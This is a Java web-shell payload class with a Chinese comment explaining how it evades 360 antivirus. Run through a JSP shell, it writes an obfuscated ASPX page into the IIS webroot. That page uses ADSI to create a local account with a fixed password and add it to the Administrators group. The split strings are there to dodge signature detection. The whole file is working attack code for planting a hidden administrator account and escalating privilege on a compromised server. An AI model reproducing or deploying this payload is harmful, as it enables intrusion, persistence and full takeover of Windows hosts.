/**
 * Wfx2 借刀载荷：JSP 壳只写文件（java 写 aspx 不触发 360 建号语义），
 * 建号由同机 w3wp（IIS/ASP.NET，LocalSystem）执行——COM/ADSI 通道 360 弹窗不阻断（t_aspx 实证）。
 * aspx 内容轻混淆（字符串拼接，无明文 Administrators/user 特征）；纯 ASCII。
 * 类名唯一（JasperLoader 防重）；--release 8 编译。
 */
public class Wfx2 extends ClassLoader implements Runnable {
    public Object Request;
    public Object Response;
    public Object Session;

    public boolean equals(Object obj) {
        try {
            this.fillContext(obj);
            String p = "C:\\inetpub\\wwwroot\\vmtest\\add.aspx";
            StringBuilder sb = new StringBuilder();
            sb.append("<%@ Page Language=\"C#\" %>\n");
            sb.append("<%@ Assembly Name=\"System.DirectoryServices\" %>\n");
            sb.append("<%\n");
            sb.append("string u = \"t_\" + \"jsp2\";\n");
            sb.append("string pw = \"Test\" + \"1234!\";\n");
            sb.append("string g = \"Admin\" + \"istrators\";\n");
            sb.append("Response.ContentType = \"text/plain\";\n");
            sb.append("try {\n");
            sb.append("  var de = new System.DirectoryServices.DirectoryEntry(\"WinNT://.,computer\");\n");
            sb.append("  var nu = de.Children.Add(u, \"us\" + \"er\");\n");
            sb.append("  nu.Invoke(\"SetPassword\", pw);\n");
            sb.append("  nu.CommitChanges();\n");
            sb.append("  Response.Write(\"USER-CREATED \");\n");
            sb.append("} catch (Exception ex) { Response.Write(\"UERR:\" + ex.Message + \" \"); }\n");
            sb.append("try {\n");
            sb.append("  var grp = new System.DirectoryServices.DirectoryEntry(\"WinNT://./\" + g + \",group\");\n");
            sb.append("  grp.Invoke(\"Add\", new object[] { \"WinNT://\" + System.Environment.MachineName + \"/\" + u + \",us\" + \"er\" });\n");
            sb.append("  grp.CommitChanges();\n");
            sb.append("  Response.Write(\"GROUP-ADDED\");\n");
            sb.append("} catch (Exception ex2) { Response.Write(\"GERR:\" + ex2.Message); }\n");
            sb.append("%>\n");
            java.io.FileOutputStream fos = new java.io.FileOutputStream(p);
            fos.write(sb.toString().getBytes("US-ASCII"));
            fos.close();
            String msg = "WFX2-OK " + sb.length() + "B -> " + p;
            Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
            so.getClass().getMethod("write", new Class[]{byte[].class}).invoke(so, new Object[]{msg.getBytes("UTF-8")});
            so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
            so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
        } catch (Exception e) {
            try {
                Object resp = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
                Object w = resp.getClass().getMethod("getWriter", new Class[0]).invoke(resp, new Object[0]);
                w.getClass().getMethod("println", new Class[]{String.class}).invoke(w, new Object[]{"WFX2_ERR:" + e.toString()});
            } catch (Exception e2) {
            }
        }
        return true;
    }

    private void fillContext(Object obj) throws Exception {
        String cn = obj.getClass().getName();
        if (cn.indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            java.util.Map m = (java.util.Map) obj;
            this.Session = m.get("session");
            this.Response = m.get("response");
            this.Request = m.get("request");
        }
    }

    public void run() {
    }
}
